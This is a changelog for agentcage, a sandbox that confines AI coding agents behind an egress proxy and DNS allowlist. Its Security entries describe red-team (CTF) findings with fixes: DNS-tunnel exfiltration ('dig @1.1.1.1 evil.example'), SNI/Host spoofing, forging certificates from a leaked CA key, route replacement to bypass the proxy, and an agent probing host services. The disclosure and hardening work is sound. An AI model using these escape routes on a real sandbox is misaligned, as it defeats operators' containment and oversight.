- **apple-container: DNS is now transparent across host network changes, and all DNS flows through the egress.** The cage's DNS upstream used to be a host-resolver IP read from `/etc/resolv.conf` and baked into the dnsmasq config at `cage update` time. On a dev laptop that switched networks (Wi-Fi/VPN) it went stale and every uncached lookup died. DNS now flows **cage → egress → vmnet gateway → host**: the cage's local dnsmasq forwards the allowlisted apexes to the egress sibling (apple-container requires macOS 26+, where inter-microVM UDP is delivered), and the egress dnsmasq forwards them to the apple vmnet gateway (`<subnet>.1`) — a host-tracking recursive resolver that apple-container NATs to the host's *current* resolver. Nothing network-specific is baked into the effective path, so DNS follows host network changes with **no restart or rebuild**, and the egress stays the single network chokepoint for *all* egress traffic including DNS UDP. Two supporting fixes: the egress dnsmasq now binds an explicit `--listen-address` on apple-container (a wildcard `0.0.0.0` listener opened the socket but did not answer the cage's queries in this microVM shape), and `cage start` re-renders the egress config from current host state (also brings apple-container to parity with the container/vm backends, which already refresh derived files on start). Live `domain add/rm` continues to hot-reload (the runtime servers-files are regenerated + SIGHUP'd in place, no cage restart).
- **container/vm: DNS now transparently tracks host network changes (no restart/rebuild).** The egress dnsmasq used to forward allowlisted zones to `cfg.dns_servers` (host resolver IPs baked at `cage update` time), and mitmproxy's own `/etc/resolv.conf` was pinned to the same baked IPs — so a Wi-Fi/VPN change left both stale until a full `cage update`. Now `supervisor-egress.sh` forwards each allowlisted apex to the egress's **default-route gateway** (derived at runtime via `ip route`; on rootless podman/netavark that's aardvark-dns, which forwards to the host's *current* resolver; on the Lima vm backend it exits via Lima's NAT), keeping `dns_servers` as a second per-zone upstream with `--all-servers` for instant fallback. mitmproxy's resolver is likewise rebuilt each start with the gateway as primary + `dns_servers` fallback (the egress `resolv.conf` bind is now `rw`); `getaddrinfo` checks `/etc/hosts` first so the e2e upstream mock is unaffected. This brings the Linux backends to parity with the apple-container vmnet-gateway behavior. (The old aardvark "intermittent forward → 502" concern was empirically disproven under churn — 600+ queries / 0 failures — and here the gateway is an explicit allowlist-scoped upstream with a deterministic fallback, not an implicit resolv.conf ordering winner.) Full transparency on the vm backend additionally requires modern podman + netavark (it currently provisions podman 4.9.3 / CNI).
- **vm backend: provision modern podman 5 + netavark/aardvark (Debian 13 trixie).** The Lima vm backend was built on Ubuntu 24.04, which ships only podman 4.9.3 and — because `provision.sh` installs with `--no-install-recommends` and never named netavark — fell back to the CNI backend with no aardvark-dns. That left the vm backend without the netavark/aardvark gateway resolver the transparent host-tracking DNS relies on. The base is now **Debian 13 "trixie" genericcloud** (sha512-pinned; Debian publishes only SHA512SUMS), whose apt repos ship **podman 5.4.2 + netavark 1.14 + aardvark-dns 1.14**. `provision.sh` now installs `netavark aardvark-dns nftables passt dbus-user-session catatonit` explicitly (all Recommends that `--no-install-recommends` would otherwise drop; `nftables` provides the `nft` binary netavark 1.14's firewall driver requires), stamps `network_backend = "netavark"` before first podman run, drops the fuse-overlayfs storage override (native rootless overlay on the 6.12 kernel), and switches apt to http mirrors (GPG-signed, and corporate TLS-inspection proxies can't break it — the same reason the old Ubuntu base used http). Validated end-to-end on Apple Silicon (vz): fresh VM boots, rootless podman 5 on netavark resolves external names via the aardvark gateway.

### Added

- **`secret_injection[].inject_headers` (list, default empty).** Extra request headers to treat as credential-bearing under the strict default — for auth headers whose name has none of the `auth`/`key`/`token` keywords (e.g. Honeycomb's `inject_headers: ["X-Honeycomb-Team"]`). Matched case-insensitively; the keyword heuristic still applies to your other headers.
- **`secret_injection[].inject_body` toggle (default `false`).** Set `inject_body: true` on a rule to also substitute placeholders in the request URL, every header, the body, and WebSocket frames. Use this for APIs that carry the credential outside a header (e.g. a `?api_key=` query parameter or a JSON body field). Response redaction and literal-value blocking are unaffected by the toggle.

## [0.22.20] - 2026-05-30

### Added

- **Pluggable secret-storage backends — `secrets.backend`.** Secret storage now goes through a `SecretStore` abstraction selectable via `secrets.backend`: `auto` (default — best encrypting backend for the platform), `systemd-creds` (Linux), `keychain` (macOS), `plaintext` (explicit opt-in). `auto` is fail-closed: it refuses cleartext unless `secrets.allow_plaintext: true`. The previous inline systemd-creds/plaintext branching in `cage create -s` / `secret set` is unified behind the abstraction (behavior-preserving on Linux).
- **macOS: secrets are encrypted at rest in the Keychain (apple-container).** Replaces the cleartext `pending_secrets.json`/0600 files. The `keychain` backend layers: it uses the **login keychain** if it's writable (unlocked GUI session), else the **System keychain** if passwordless `sudo` for `/usr/bin/security` is configured (`sudo -n` — headless-capable, host-key encrypted), else fails closed (never prompts). At `cage start`, secret values are materialized from the keychain into the egress bind-mount **only transiently** and wiped once the egress has loaded them — nothing cleartext persists at rest (only a non-secret key-name index remains on disk). Validated end-to-end on Apple Silicon.

### Changed

- **Secrets are fail-closed on Linux — no silent cleartext fallback.** When systemd-creds encryption is unavailable or fails, `cage create -s` and `secret set` previously fell back to storing the value as an *unencrypted* podman secret. They now refuse and error out unless the operator explicitly opts in with `secrets.allow_plaintext: true` in cage.yaml (or uses an explicit `podman:` source). New `secrets.allow_plaintext` config field (default `false`); opting in prints an `UNENCRYPTED` warning. (macOS Keychain-backed storage for apple-container is a separate follow-up.)

## [0.22.19] - 2026-05-29

### Removed

- **Dead code cleanup (no behavior change).** Removed unreachable/dead internals surfaced by a complexity sweep: the never-called `_exit_apple_container_unsupported` helper, the permanent no-op `_ensure_dns_quadlet_current` stub (and its call sites + tests), the unused `_systemd_creds_usable` shim, a redundant second `get_backend()` call in `cage exec`, two unused imports in `config.py`, and the write-only `InspectionResult.score` field. Purely subtractive; all behavior is unchanged.
- **Deleted the dead `apple-container/allowlist_addon.py` (1,444 lines).** Secret injection / redaction is now unified on the single shared `data/proxy/addon.py` + `SecretInjector` for *both* the container and apple-container backends, gated on the authoritative TLS-SNI host (strict SNI↔Host equality, CTF F3) before any injection. `allowlist_addon.py` was the pre-2-microVM Apple egress addon, superseded by the shared `addon.py` (which the egress supervisor loads via `mitmdump -s addon.py`); it was no longer staged into any image, imported, or loaded — only kept alive by direct-import unit tests. Removed it and its ~1.4k lines of now-redundant tests; ported the addon's inspector-chain orchestration (block→403, flag→record, empty→passthrough) to live tests against `addon.py` so coverage stays on the shipping code. No deployed code path changes.

## [0.22.18] - 2026-05-29

### Added

- **CLI ergonomics for docker/podman/systemctl users.**
  - `cage create` now accepts the config **positionally** (`agentcage create ./cage.yaml`) as well as via `-c` (docker/podman `create`/`run` style); giving it both ways errors.
  - `cage logs` gained `--tail` (docker/podman alias for `-n/--lines`) and `--since` (journalctl/docker time filter, threaded to journalctl on container/vm; warned-and-ignored on apple-container, which can't honor it).
  - `cage status [NAME]` is now a real `systemctl status`-style command: with a NAME it shows that cage's detail (same as `cage show`); with no argument it lists all cages. `status` (group + top-level) previously always listed and ignored any NAME.

## [0.22.17] - 2026-05-29

### Changed

- **A scaffold is now a one-shot generator, not a live dependency — `cage
  update` freezes a cage's `cage.yaml` and `Containerfile`.** Previously
  `cage update` (without `-c`) silently re-staged the scaffold's
  `Containerfile` over the cage's staged copy (clobbering any operator
  edits), re-rendered the scaffold template to patch `command`/`env`, and
  auto-bumped scaffold-declared build args. It now does none of that: the
  cage owns its `cage.yaml` + `Containerfile` from create time onward, and
  `cage update` only rebuilds the staged Containerfile, pulls fresh base
  images, and restarts. The stored config is never mutated. The freeze
  lives in the shared CLI path, so it is consistent across the container,
  vm, and apple-container backends. To change config, edit the staged
  files, use `cage edit`, or pass a new config with `cage update -c <file>`.
- **apple-container builds the cage's own staged Containerfile, not the live
  scaffold.** The apple-container backend previously (re)built the scaffold
  image from the live scaffold directory on disk via `build_scaffold_images`,
  using the scaffold's unpinned build args — so an agentcage upgrade that
  changed a scaffold leaked into existing cages on `cage update`
  (especially under `--no-cache`/`--pull`). It now builds `container.image`
  from the cage's per-cage staged `Containerfile` with point-in-time build-arg
  resolution, exactly like the container/vm backends. Verified on macOS 26 /
  Apple `container` 0.12.3: an edit to the staged Containerfile is applied on
  `cage update`, while a change to the live scaffold is not.

### Added

- **`cage show` now prints a `Build:` line** with the path of the staged
  `Containerfile` that `cage update` actually builds — making it obvious
  the cage builds its own copy in the state dir, not the file you authored
  at create time. The build step also echoes the resolved Containerfile
  path (`Building <image> from <path>...`).

## [0.22.16] - 2026-05-29

### Added

- **Top-level CLI aliases — drop the `cage` group prefix for common
  commands.** `agentcage ls`/`ps`/`status` (→ `cage list`), `rm`/`delete`
  (→ `cage destroy`), `restart`/`reload`, `show`/`describe`/`inspect`,
  `edit`/`config`, and `stop`/`start`/`logs`/`exec`/`shell`/`update` now
  work at the top level as shortcuts for their `cage <cmd>` equivalents
  (also adds the previously-missing `update` mapping). `agentcage --help`
  lists the aliases.


### Fixed

- **`fix(egress/dns)`: container/vm egress no longer intermittently
  returns 502 Bad Gateway for allowlisted hosts (resolv.conf ordering
  race).** The egress sidecar joins two aardvark-dns-enabled podman
  networks — the per-cage `<name>-net` and the default `podman` network.
  podman injected aardvark's address as the *first* nameserver in the
  egress's auto-generated `/etc/resolv.conf`, ahead of the upstream
  resolvers passed via the quadlet's `DNS=` directive. mitmproxy resolves
  allowlisted upstream hostnames (e.g. `archive.ubuntu.com`) via that
  resolv.conf, so whenever aardvark won the order and failed to forward
  the external name — which it does intermittently after rapid
  `cage create`/`cage destroy` churn degrades the aardvark network state
  — mitmproxy got "Name or service not known" and returned
  `502 Bad Gateway [IP: <egress>:8080]` to the cage for *every*
  allowlisted host. (The allowlist-gate 403 path was unaffected because
  it short-circuits before any upstream resolution, which is why blocked
  domains still got a clean 403 while allowed ones 502'd.) The fix
  bind-mounts a deterministic `resolv-egress-<name>.conf` (written by
  `services.write_resolv_files` with only `config.dns_servers`) at the
  egress's `/etc/resolv.conf` and drops the racy `DNS=` directive
  entirely. The egress never needs aardvark name resolution — it only
  resolves real upstream hostnames for mitmproxy, and the cage's DNS goes
  through the egress's bundled allowlist-scoped dnsmasq — so removing
  aardvark from the egress's resolution path eliminates the race
  deterministically. Mirrors the cage's existing `resolv-<name>.conf`
  bind and the apple-container resolv.conf rewrite (0.22.11). Replaces
  the previous "restart the egress sidecar" band-aid workaround.
- **`cage show` now reports per-secret present/missing status on
  apple-container.** It previously printed `N expected (status not tracked on
  apple-container)` because host podman — the secret store on the container
  backend — doesn't exist on macOS. But the staged keys already live in
  `pending_secrets.json`, so `cage show` now reads them from there (the same
  source `secret list` uses) and prints the same `Secrets: provided/expected
  (N missing)` summary as the container/vm backends.
- **apple-container `cage logs` now honors `--service` and `--severity`.**
  On apple-container the CLI helper hardcoded the cage container name and
  always tailed the cage microVM: `--service egress` was silently ignored
  (so operators could never reach the `<name>-egress` mitmproxy/dnsmasq VM's
  logs), and `--severity`/min-level filtering was a no-op. `cage logs` now
  routes through the backend's `logs_argv` so `--service egress` tails
  `<name>-egress` and `--service cage` tails the cage VM, with invalid
  service values rejected cleanly. Apple's `container logs` has no severity
  flag, so `--severity` is now applied client-side on the streamed lines
  (using the same `_classify_line` heuristic as the container/vm backends).
  Because Apple's runtime can only tail one microVM at a time, the implicit
  both-services default tails the cage VM and prints a one-line stderr
  warning pointing at `--service egress` rather than silently dropping the
  egress stream. Verified on real hardware (`--service egress` tails the
  egress supervisor logs, `--service cage` the cage-init logs).
- **apple-container `cage audit --since` is now honored instead of being
  silently ignored.** On apple-container the audit log is a host-bind-mounted
  `audit.jsonl` read with `tail`, which has no journalctl-style time index, so
  `--since` had no effect (a docstring even falsely claimed `AuditFilter`
  applied time filtering — it had no time field). `AuditFilter` now carries an
  optional `since` datetime and drops records whose timestamp is older than the
  cutoff. `cage audit` parses `--since` with the same `1h`/`30m`/`7d`/ISO-date
  parser used by `cage har` and applies it post-parse on apple-container, giving
  parity with the native journalctl `--since` on the container/vm backends
  (both the batch table and the `--summary` path). A bad `--since` value now
  fails loudly instead of being ignored. Verified on real hardware
  (`--since 1h` drops a 2020 record, keeps a current one; a far-future
  `--since` drops both; a malformed value errors).

## [0.22.15] - 2026-05-29


### Fixed

- **apple-container `cage create`/`update` now honor `--no-cache` and
  `--pull`.** Both flags were silently ignored on apple-container: they were
  only wired into the container backend's image build, while
  `build_and_deploy` never forwarded them to `AppleContainerBackend.
  build_artifacts`, and the egress/scaffold builds short-circuited whenever
  the image tag already existed. Now the flags thread through every apple
  build step — the shared egress image, the scaffold image, and the per-cage
  wrapper — mapping to `container build --no-cache` / `--pull` and bypassing
  the "skip if present" checks so a forced rebuild actually rebuilds.
  `--pull` additionally re-pulls a genuinely-remote user image even when a
  copy is cached (a local-only `localhost/` ref is still never pulled — its
  freshness comes from the forced scaffold rebuild).

## [0.22.14] - 2026-05-29


### Fixed

- **apple-container `domain add`/`rm` no longer rebuilds the image and
  restarts the cage.** A domain-allowlist change rebuilt the wrapper image
  and did a full cage stop→start — which killed any interactive session
  running in the cage (e.g. `agentcage run`) on every edit. The egress
  allowlist is no longer baked into the image; it's host-rendered and
  bind-mounted into the egress microVM, so the backend now applies a domain
  change exactly like the container/vm backends: re-render the bind-mounted
  `dns-allowlist.conf`/`proxy-config.yaml` in place, validate with
  `dnsmasq --test`, and SIGHUP dnsmasq (the mitmproxy addon hot-reloads
  `proxy-config.yaml` via its mtime poll). The cage microVM is untouched, so
  sessions survive. A malformed allowlist is reverted instead of signalled in.

## [0.22.13] - 2026-05-29

### Removed

- **Dropped the `alpine` scaffold.** Its only distinguishing feature over
  `busybox` was a package manager (`apk`), but the apple-container backend
  can't build an Alpine-based cage at all: the wrapper image build runs
  `useradd` (to create the `acdns`/`cage` users), which Alpine's busybox
  userland doesn't provide, so `cage create --isolation apple-container`
  with an Alpine base fails at wrapper-build stage with `useradd: not found`.
  Rather than ship a scaffold that's broken on one of the three backends,
  use `debian` (apt-based, still small) when you need a package manager, or
  `busybox` for a minimal no-package-manager base. Scaffolds are discovered
  by directory listing, so removing the dir fully de-registers it from
  `agentcage run`, `--scaffold`, and the alias map.


### Fixed

- **apple-container no longer attempts a doomed registry pull of local
  images.** `build_artifacts` pulled `container.image` unconditionally,
  before checking the local image store — so every scaffold `cage create`
  ran `container image pull localhost/agentcage-scaffold-<name>:latest`,
  which can never resolve in a registry. That burned a multi-second
  connection timeout and printed an alarming `POSIXErrorCode 61 / Connection
  refused` on the happy path (it only succeeded via a local fallback), and a
  mistyped/unbuilt `localhost/` tag surfaced as that same cryptic error
  instead of a clear cause. Now the local store is checked first: a present
  image is used as-is (no pull), a missing `localhost/` ref fails fast with
  an actionable message (it's never pulled), and only a genuinely-remote,
  genuinely-absent image is pulled from a registry.

- **apple-container workspace mount no longer disappears on restart.** The
  scaffold workspace bind is `${PROJECT_DIR}:/workspace`, and `PROJECT_DIR`
  only exists in the environment of the `agentcage run` process. The backend
  persisted that literal string into `metadata.json` and expanded it lazily
  at every `start()` — so any start outside the original run process (launchd
  autostart, reboot, `cage start`, `cage restart`) had no `PROJECT_DIR` set,
  tripped `_user_volume_argv`'s unresolved-`$` guard, and silently dropped the
  workspace (cage came up with no `/workspace`). `generate_units` now expands
  and `$HOME`-validates volume host paths at create/update time and bakes the
  absolute path into the unit JSON — matching how the container/vm backends
  resolve volumes at generate time (`quadlets.py`). The mount now survives
  restarts; `_user_volume_argv` at `start()` is an idempotent revalidation
  rather than a re-expansion. Volumes that can't be resolved (unset variable)
  or escape `$HOME` are dropped at create time with a warning instead of
  failing silently later.
- **apple-container now honors `cage.yaml`'s egress port policy.** The
  `{name}-egress` microVM's supervisor builds its iptables filter from
  `INSPECTED_TCP_PORTS` / `PASSTHROUGH_TCP_PORTS` / `ALLOW_UDP_PORTS`, but
  `start()` previously hardcoded only `ALLOW_UDP_PORTS=53` and never read
  `ports.tcp.allow` / `ports.tcp.passthrough` / `ports.udp.allow` — so a
  cage that narrowed, widened, or added passthrough/UDP ports had its
  policy silently dropped and fell back to the supervisor's default
  "80 443". `generate_units()` now persists the resolved policy (computed
  via the same `_effective_port_policy` the container/vm quadlet path
  uses) into `metadata.json`, and `start()` feeds all three env vars to
  the egress argv. Port 53 remains unioned into the UDP set so in-cage
  DNS keeps working even when `ports.udp.allow` is empty.

### Changed

- **apple-container now warns when `container.ports` (inbound published
  ports) is set.** On the container/vm backends a `container.ports:` entry
  becomes an egress `PublishPort=` plus a reverse-mode mitmdump listener,
  exposing a cage service to the host through the inspector chain. Apple's
  `container` runtime has no host-port-publishing equivalent (no
  `--publish`; it uses VMNET_SHARED_MODE NAT and reaches containers by their
  vmnet-assigned IP), so the entry was silently dropped. `validate_config`
  now surfaces it alongside the other apple-container parity warnings so
  operators stop being surprised by an inbound service that never becomes
  reachable on the host. (Tracked in #120.)

### Added

- **`cage secret set`/`list`/`rm` now work on the apple-container
  backend.** They previously exited with "not yet implemented for the
  apple-container backend (see issue #120)", forcing operators to edit
  `cage.yaml` and re-run `cage update` to change a single secret.
  apple-container has no host-podman secret store; the commands now read
  and rewrite the cage's `pending_secrets.json` (mode 0600) — the same
  file the backend's `_stage_secrets` reads at `start()` to bind-mount
  cleartext into the egress microVM. `set` upserts a key, `rm` drops one,
  and `list` cross-references expected secrets to flag MISSING entries;
  all three never touch host podman (which doesn't exist on most macOS
  hosts). A running cage is auto-restarted so the re-staged secret takes
  effect.

## [0.22.12] - 2026-05-28

### Security

- **apple-container cage workload can no longer DNS-tunnel via direct
  UDP `:53` to external resolvers.** The previous release shipped a
  scoped in-cage dnsmasq, but a uid-1000 process could simply `dig
  @1.1.1.1 evil.example` instead of using the local resolver —
  uncovered by the next CTF run as a clean exfil channel with no
  audit trail. Tighten the cage's iptables `OUTPUT` chain: allow
  loopback UDP `:53` first (so the workload's regular
  `getent`/`gethostbyname` lookups reach 127.0.0.1), then DROP any
  UDP `:53` packet not originated by the in-cage dnsmasq uid
  (`acdns`, uid 201) via the `xt_owner` module. Cage exec `--user 0`
  still can't bypass — the exec wrapper drops `CAP_NET_ADMIN` before
  exec, so root can't flush iptables. Also tightens the existing
  cage→apple-host-gateway block to DROP all UDP (not just non-`:53`)
  now that DNS has its own loopback path.

## [0.22.11] - 2026-05-28

### Security

- **apple-container cage now runs a local dnsmasq scoped to the per-
  cage `domains.allow` apexes** (CTF F2, HIGH severity). Pre-fix the
  cage's `/etc/resolv.conf` defaulted to the apple-vmnet host gateway
  (`<subnet>.1`) whose recursive resolver answered arbitrary queries —
  a clean DNS-tunnel exfil channel that bypassed the egress filter
  (the apex-scoped dnsmasq runs in the egress sibling, not the host).
  The obvious fix — repoint `resolv.conf` at the egress sibling's
  dnsmasq (`<subnet>.2:53`) — doesn't work because macOS vmnet drops
  inter-microVM UDP at the framework layer (verified against
  `apple/container` source — `NonisolatedInterfaceStrategy.swift:32-56`
  uses `VMNET_SHARED_MODE` NAT, which state-tracks TCP and ICMP but
  drops direct UDP between peer microVMs). The fix is a local
  dnsmasq inside the cage VM: the wrapper Containerfile now installs
  `dnsmasq-base` + creates a dropped-priv `acdns` user;
  `cage-init.sh` stage A' launches dnsmasq on loopback (`--bind-
  interfaces --except-interface=eth0`) with the same per-cage
  `dnsmasq.conf` the egress sibling reads (bind-mounted from the
  host's egress-config dir); `/etc/resolv.conf` is rewritten to
  `nameserver 127.0.0.1`. The egress sibling's iptables `FORWARD`
  chain now ACCEPTs UDP `:53` (via `ALLOW_UDP_PORTS=53`) so the
  cage's dnsmasq can reach its upstream forwarders. Closes #213.

## [0.22.10] - 2026-05-28

### Security

- **container + vm backends: cage no longer mounts the egress CA private
  key.** Previously the cage's `/certs:ro` bind exposed the whole
  `agentcage-certs-<name>` podman volume — including mitmproxy's
  `mitmproxy-ca.pem` (cert + private key) and the `.p12` bundles. Today
  the file mode (0600) + uid mismatch (199 vs 1000) blocked reads, but
  any future uid-map regression, mount-mode flip, or container escape
  would have promoted "escape this cage" into "mint trusted certs for
  every allowlisted host." CTF re-run on 0.22.7 flagged this as F6
  (container) and F9 (vm); both reports recommended the apple-container
  split done in #208.

  Split the volume mirroring the apple-container fix:
  - New `<name>-public-certs.volume` quadlet (`agentcage-public-certs-<name>`
    podman volume) holds the published public cert only.
  - Egress mounts BOTH: `agentcage-certs-<name>` at `/home/acproxy/.mitmproxy`
    (RW, for mitmproxy's own use including the private key) AND
    `agentcage-public-certs-<name>` at `/home/acproxy/public-certs` (RW,
    target of `supervisor-egress.sh` Step E's `install -m 0644 ...
    mitmproxy-ca-cert.pem`).
  - Cage now mounts ONLY `agentcage-public-certs-<name>` at `/certs:ro` —
    no path to the private key, regardless of uid mapping or file mode.

  Lifecycle wiring (`backends/container.py`, `backends/vm.py`) updated to
  start, restart, enumerate, and tear down the new volume alongside the
  existing one. `_QUADLET_FILES` includes the new suffix so `cage destroy`
  cleans it up.

## [0.22.9] - 2026-05-28

### Security

- **Egress addon now enforces strict SNI ↔ Host header match.** CTF
  finding F3 from the 0.22.6 re-run, HIGH severity. The previous
  `request()` hook rewrote `flow.request.host = pretty_host`
  unconditionally, so when a cage opened TLS with `SNI=A` and sent
  HTTP `Host: B` inside the TLS, mitmproxy's upstream connection
  followed the Host header (B) while every forensic identifier
  downstream (audit logs, allowlist decisions, secret-injection rule
  selection) keyed on A — the attacker chose which one fired at each
  decision point. CTF demonstrated by reaching api.anthropic.com over
  TLS with `SNI=evil.example` (Cloudflare's `set-cookie: Domain=
  api.anthropic.com` confirmed the upstream was real api.anthropic.com,
  no 403 from the addon). The fix adds a pre-rewrite check: if both
  SNI and Host are present and don't match (case-insensitive, port-
  stripped, trailing-dot tolerated), the addon emits 403 with reason
  `SNI/Host header mismatch`. HTTP requests with no SNI fall through
  to the Host header as before. Reverse-proxy flows are exempt — the
  SNI/Host relationship there is between an external client and the
  proxy's configured upstream.

## [0.22.8] - 2026-05-28

### Security

- **apple-container cage→host-gateway TCP and non-DNS UDP are now
  blocked at cage-init.** Headline finding F1 from the CTF re-run on
  0.22.6: Apple's container runtime puts the macOS host on the cage's
  vmnet subnet as the `.1` address, and the host's loopback services
  (sshd on `:22`, Apple Remote Desktop on `:5900`) were reachable
  directly via that gateway — completely OUTSIDE the egress proxy at
  `192.168.65.2:8080`, which only handles `:80`/`:443` via the
  REDIRECT rule. claude demonstrated banner-grabbing OpenSSH 10.2 and
  RFB 003.889 from inside the cage. Wrapper Containerfile now installs
  `iptables`; cage-init.sh stage B' (new) derives the host-gateway IP
  as `<subnet>.1` from the cage's own eth0 address and installs
  `iptables -A OUTPUT -d <gw> -p tcp -j DROP` plus
  `-p udp ! --dport 53 -j DROP`. UDP `:53` is kept open as a temporary
  exception because the cage's `/etc/resolv.conf` still points at the
  apple gateway in this commit (closed in a follow-up PR for F2).

## [0.22.7] - 2026-05-28

### Changed

- **apple-container scaffold-default warnings are no longer noisy.**
  Pre-0.22.7 every `agentcage run` on apple-container emitted three
  warnings about `container.tmpfs`, `container.userns`, and
  `container.read_only` — all triggered by the scaffold's standard
  defaults, not by operator intent. Predicates tightened:
  - `read_only`: warn only when explicitly set to `true` (real
    conflict — apple-container's rootfs is always RW). The default
    `false` matches backend behavior; no warning.
  - `userns`: warn only when set to something other than `"keep-id"`.
    The scaffold ships `keep-id` for the container backend's rootless-
    podman UID mapping; on apple-container the supervisor's drop-to-
    uid-1000 already achieves the same outcome.
  - `tmpfs`: warn only when the operator has multiple entries or a
    non-`/tmp` target. A single `/tmp:...` entry is the scaffold
    default; the cage's `/tmp` lives in the RW rootfs and is
    functionally writable for the workload.
  Explicit operator overrides still surface — only the defaulted
  noise is suppressed.

## [0.22.6] - 2026-05-28

### Security

- **apple-container cage no longer sees the egress's CA private key.**
  Headline finding from the CTF re-run on 0.22.5 (`F1`): the cage
  bound `certs_dir` (mitmproxy's full `~/.mitmproxy/` dir) at `/certs`
  so claude-code could install the public CA cert into its trust
  store. That dir also holds `mitmproxy-ca.pem` and `mitmproxy-ca.p12`
  (the CA *private* key + PKCS#12), mode 0600 but identity-mapped to
  uid 1000 via virtiofs — so a uid-1000 cage workload could read the
  key and sign a forged cert for any allowlisted host (the CTF
  generated a `forged-anthropic.crt` that verified cleanly against the
  cage's trust store). Regression introduced by #205 (the 0.22.3 CA
  env-var fix). Split the bind: cage now mounts a new
  `public_certs_dir` containing only `mitmproxy-ca-cert.pem`, populated
  by `supervisor-egress.sh` Step E (`install -m 0644 "$CA_PATH"
  /home/acproxy/public-certs/mitmproxy-ca-cert.pem`). The full
  `~/.mitmproxy/` dir stays egress-only.

## [0.22.5] - 2026-05-28


### Fixed

- **Egress secret-injection now works on the apple-container backend.**
  The mitmproxy `SecretInjector` only read real secret values from
  `os.environ[<env_name>]`. The container/podman backend wires that
  via Quadlet `Secret=type=env,target=<KEY>`, but apple-container
  deliberately doesn't pass cleartext via `-e KEY=VAL` (would leak
  through `container inspect` and process listings) — instead it
  bind-mounts the secret values as 0600 files at
  `/home/acproxy/secrets/<env-name>` on the egress sibling. The
  injector was unaware of those files, so on apple-container every
  outbound request sent the literal `{{PLACEHOLDER}}` upstream and got
  401'd. Add a file-delivery fallback: when env lookup misses, read
  from `$AGENTCAGE_SECRETS_DIR/<env-name>` (defaults to
  `/home/acproxy/secrets`). Env still takes precedence so the
  container backend's behavior is unchanged.

## [0.22.4] - 2026-05-28


### Fixed

- **apple-container cage workload now sees `HOME=/home/<user>`, not
  `HOME=/root`** (companion fix to 0.22.3). cage-init.sh stage D's
  capsh-drop and the F3 `cage exec` setpriv wrapper both change uid
  but leave env vars alone, so the dropped-priv workload inherited
  root's `HOME=/root` — which is mode 0700 and unreadable to uid
  1000. claude-code 2.1.x reads/writes `~/.claude/` on startup and,
  on EACCES there, silently exits 0 from `claude -p` (no error
  message, no stderr). Same surface hits npm (`~/.npm`),
  pip (`~/.cache/pip`), and anything else touching XDG_* paths.
  Stage D now exports `HOME`/`USER`/`LOGNAME` derived from
  `getent passwd 1000` before exec'ing capsh; the `cage exec`
  wrapper does the same via a small `sh -c` shim around setpriv.

## [0.22.3] - 2026-05-28


### Fixed

- **apple-container cage now trusts the egress MITM CA** via env vars,
  not just the system trust store. The 0.22.0 3→2-service unification
  (#200) dropped the `SSL_CERT_FILE` + `NODE_EXTRA_CA_CERTS` env vars
  the old single-VM supervisor.sh used to wire up; the slimmed cage VM
  was left relying only on cage-init.sh stage C's
  `update-ca-certificates` dance, which races with workload startup
  and silently no-ops on non-debian bases. Without these env vars
  `curl https://api.anthropic.com` inside the cage failed with
  "unable to get local issuer certificate", and claude-code 2.1.x
  silently exited 0 from `-p` when its HTTPS call failed — meaning
  the CTF agent (and every other claude-code workload on
  apple-container since 0.22.0) was running blind. Wire the two env
  vars at `container run` time so HTTPS clients trust the proxy CA
  immediately. Mirrors `cage.container.j2` lines 14-15 on the
  container backend.

## [0.22.2] - 2026-05-27

### Security

- **apple-container `cage exec` no longer arrives with NoNewPrivs=0 +
  CapBnd=0xa80435fb** (CTF F3). Previously every `container exec`
  session arrived at the cage workload with the container's full
  --cap-add set (CAP_NET_ADMIN among them) and NoNewPrivs unset, so a
  uid-1000 process could exploit any setuid-root binary in the base
  image (ubuntu:24.04 ships `/usr/bin/su` as mode-4755) to regrant
  CapEff = CapBnd and chain to the F2 route-replace bypass without
  --as-root. Wrap the exec in `setpriv --reuid=1000 --regid=1000
  --clear-groups --no-new-privs --bounding-set=-all --inh-caps=-all`;
  initial USER is image-root so setpriv has CAP_SETPCAP to clear the
  bounding set. New posture matches cage-init.sh stage D's capsh-drop
  exactly (Uid=1000, CapBnd=0, NoNewPrivs=1).
- **apple-container `cage exec --as-root` drops CAP_NET_ADMIN**
  (CTF F2). The cage VM is started with `--cap-add CAP_NET_ADMIN`
  because cage-init.sh stage B needs it to install the default route
  via the egress sibling. Apple's runtime reconstructs that cap in
  CapEff on every `container exec --user 0`, so before this fix an
  operator with `--as-root` could `ip route replace default via
  <apple-gw>` and reach the open internet without mitmproxy
  interposition — a full egress bypass via the operator-debug door.
  Wrap `--as-root` in `setpriv --bounding-set=-net_admin
  --inh-caps=-net_admin`; uid stays 0 (operator's debug intent) but
  NET_ADMIN is cleared from CapBnd, so route replace returns EPERM.
  CHOWN/FOWNER/SETUID/SETGID/SETPCAP/etc. survive so apt-get install
  and similar debug ops still work.

### Added

- **`cage create` warns when an apple-container cage has rw host bind
  mounts** (CTF F4). apple-container uses Apple's identity uid_map
  (`0 0 4294967295` — no user-namespace shift). Any rw host bind
  mount lets the cage workload write to anything readable by the
  macOS user via the virtiofs lower layer. Container/VM backends
  shift uids via rootless podman's user namespace so they don't have
  this property. Doc-only — doesn't block create; named volumes and
  `:ro` binds are exempted.

### Known residuals

- **DNS-tunnel exfil via Apple's vmnet gateway** (CTF F1) is still
  open on apple-container. Cage's `/etc/resolv.conf` points at
  `192.168.65.1` (Apple's container vmnet gateway, real public DNS)
  rather than the egress sibling's dnsmasq. Rewriting it to the
  egress was attempted and confirmed to break apt-get update entirely
  — Apple's container network plugin silently drops UDP/53 between
  sibling containers (verified via `/proc/net/udp` drop-counter on
  the dnsmasq socket: zero packets delivered despite TCP-handshake
  reachability). Closing this requires either moving dnsmasq into the
  cage VM or a different cross-VM transport. Tracked for v0.23.

## [0.22.1] - 2026-05-27


### Fixed

- `agentcage cage list` no longer tags every newly-created cage as
  `(legacy v0.21 — destroy + recreate)`. `agentcage run` was writing
  `metadata.json` with only `scaffold` and `lifecycle`; the v0.22
  legacy-cage detector reads `agentcage_version` and defaults missing
  values to `0.0.0`, which parses as `(0, 0) < (0, 22)`. `agentcage
  cage create` already wrote the version. `agentcage run` now does
  too. Cages created on v0.22.0 via `agentcage run` keep showing as
  legacy until you destroy + recreate them, or hand-edit
  `~/.config/agentcage/cages/<name>/metadata.json` to add
  `"agentcage_version": "0.22.1"`.

## [0.22.0] - 2026-05-27

### Changed

- **Per-cage container shape collapses from 3 services to 2** (cage +
  proxy + dns → cage + egress). The new `agentcage-egress` image bundles
  mitmproxy + dnsmasq + iptables behind a single tini-supervised PID 1.
